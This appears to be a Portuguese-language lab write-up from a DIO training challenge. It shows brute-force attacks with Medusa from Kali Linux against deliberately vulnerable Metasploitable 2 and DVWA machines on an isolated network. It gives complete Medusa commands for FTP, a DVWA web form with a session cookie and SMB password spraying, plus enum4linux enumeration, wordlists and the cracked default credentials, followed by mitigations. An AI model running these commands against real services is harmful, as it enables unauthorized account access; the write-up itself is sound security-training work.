# Força Bruta com Medusa e Kali Linux

Projeto desenvolvido como desafio da DIO, simulando ataques de força bruta em um ambiente controlado para fins de estudo em segurança da informação.

## 🎯 Objetivo

Compreender e exercitar ataques de força bruta em diferentes serviços (FTP, aplicação web e SMB), utilizando o **Kali Linux** e a ferramenta **Medusa**, contra ambientes intencionalmente vulneráveis (**Metasploitable 2** e **DVWA**), além de propor medidas de mitigação.

## 🧪 Ambiente de Testes

| VM | Função | IP |
|---|---|---|
| Kali Linux 2026.3 | Máquina atacante | 192.168.56.102 |
| Metasploitable 2 | Alvo (FTP, SMB, DVWA) | 192.168.56.101 |

- Virtualização: VirtualBox
- Rede: Host-only (isolada da internet e da rede local)
- Ferramentas: Nmap, Medusa, Hydra (opcional), navegador (para DVWA)

> ⚠️ Ambiente usado exclusivamente em laboratório isolado, sem acesso à internet, apenas para fins educacionais.

## 🔍 1. Reconhecimento (Nmap)

```bash
nmap -sV 192.168.56.101
```

Resultado real obtido: portas abertas incluindo FTP (2121 - ProFTPD 1.3.1), SMB (139/445 - Samba), HTTP (80 - Apache/DVWA), MySQL (3306), PostgreSQL (5432), entre outras.

## 📁 2. Wordlists

`wordlists/usuarios.txt`
msfadmin
admin
root
user

`wordlists/senhas.txt`
123456
msfadmin
password
toor
admin123

## 🐚 3. Ataque de Força Bruta em FTP

```bash
medusa -h 192.168.56.101 -U usuarios.txt -P senhas.txt -M ftp -n 2121
```

- `-h`: host alvo
- `-U` / `-P`: wordlists de usuário e senha
- `-M`: módulo do serviço (ftp)
- `-n`: porta não padrão (ProFTPD rodando na 2121)

**Resultado:** credencial válida encontrada → `ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]`

Validação manual:
```bash
ftp 192.168.56.101 2121
```
Login bem-sucedido com `msfadmin:msfadmin` (`230 User msfadmin logged in`).

## 🌐 4. Ataque em Formulário Web (DVWA)

Configurado o DVWA com nível de segurança **Low**, usando o módulo `web-form` do Medusa (verificado com `medusa -M web-form -q`) contra a página **DVWA Brute Force** (`/dvwa/vulnerabilities/brute/`, requisição GET).

Foi necessário capturar o cookie de sessão autenticada (PHPSESSID) e o cookie de nível de segurança via DevTools do navegador (F12 → Storage → Cookies), pois a página exige login prévio.

```bash
medusa -h 192.168.56.101 -U usuarios.txt -P senhas.txt -M web-form \
  -m FORM:"/dvwa/vulnerabilities/brute/" \
  -m FORM-DATA:"get?username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Username and/or password incorrect." \
  -m CUSTOM-HEADER:"Cookie: PHPSESSID=<id_da_sessao>; security=low"
```

**Resultado:** `ACCOUNT FOUND: [web-form] Host: 192.168.56.101 User: admin Password: password [SUCCESS]`

> ⚠️ Nota técnica: a primeira tentativa usou o módulo `-M http` (para autenticação HTTP Basic), que não é adequado para formulários web — o Medusa emitiu avisos de parâmetros inválidos e retornou falsos positivos. O módulo correto para formulários é `web-form`.

## 🖥️ 5. Password Spraying em SMB

Enumeração de usuários:
```bash
enum4linux -U 192.168.56.101
```
**Resultado:** enumeração anônima bem-sucedida, expondo contas do sistema como `msfadmin`, `root` (indiretamente), `sshd`, `ftp`, `postfix`, `mysql`, entre outras — vulnerabilidade de divulgação de informação via SMB.

Password spraying (uma senha comum contra os usuários enumerados):
```bash
medusa -h 192.168.56.101 -U usuarios.txt -p senha123 -M smbnt
```
**Resultado:** nenhuma credencial encontrada com essa senha (todas as tentativas falharam) — demonstra que o spraying depende da senha testada coincidir com a real, mas a enumeração anônima já representa um risco por si só.

## 📊 Resultados

| Serviço | Usuário | Senha | Status |
|---|---|---|---|
| FTP (porta 2121) | msfadmin | msfadmin | ✅ Credencial encontrada |
| DVWA Brute Force | admin | password | ✅ Credencial encontrada |
| SMB - Enumeração | — | — | ✅ Usuários expostos (enum4linux) |
| SMB - Password Spraying | msfadmin/admin/root/user | senha123 | ❌ Sem sucesso (senha incorreta) |

**Evidências:**

![Nmap scan](01-nmap-scan.png)
![FTP - Medusa encontrou credencial](02-ftp-medusa-success.png)
![FTP - validação manual do login](03-ftp-validacao-login.png)
![Ajuda do módulo web-form do Medusa](04-medusa-web-form-help.png)
![DVWA - Medusa encontrou credencial](05-dvwa-medusa-success.png)
![SMB - enumeração de usuários](06-smb-enum4linux.png)
![SMB - comando de password spraying](07-smb-spray-comando.png)
![SMB - resultado do password spraying](08-smb-spray-resultado.png)

## 🛡️ Mitigações

- **Bloqueio de conta** após N tentativas falhas (fail2ban, lockout policy)
- **Autenticação multifator (MFA)**
- **Senhas fortes** e políticas de complexidade obrigatórias
- **Rate limiting** e CAPTCHA em formulários web
- **Desativar serviços desnecessários** (FTP anônimo, SMBv1)
- **Monitoramento** de logs e alertas de tentativas repetidas (IDS/SIEM)

## 📚 Aprendizados

Este laboratório demonstrou como senhas fracas e ausência de controles de tentativas tornam serviços expostos vulneráveis a ataques automatizados simples, reforçando a importância de defesa em profundidade.

## ⚖️ Aviso Legal

Testes realizados em ambiente controlado e isolado (VirtualBox, rede host-only), sem impacto em sistemas de terceiros. Nunca realize este tipo de teste sem autorização explícita.
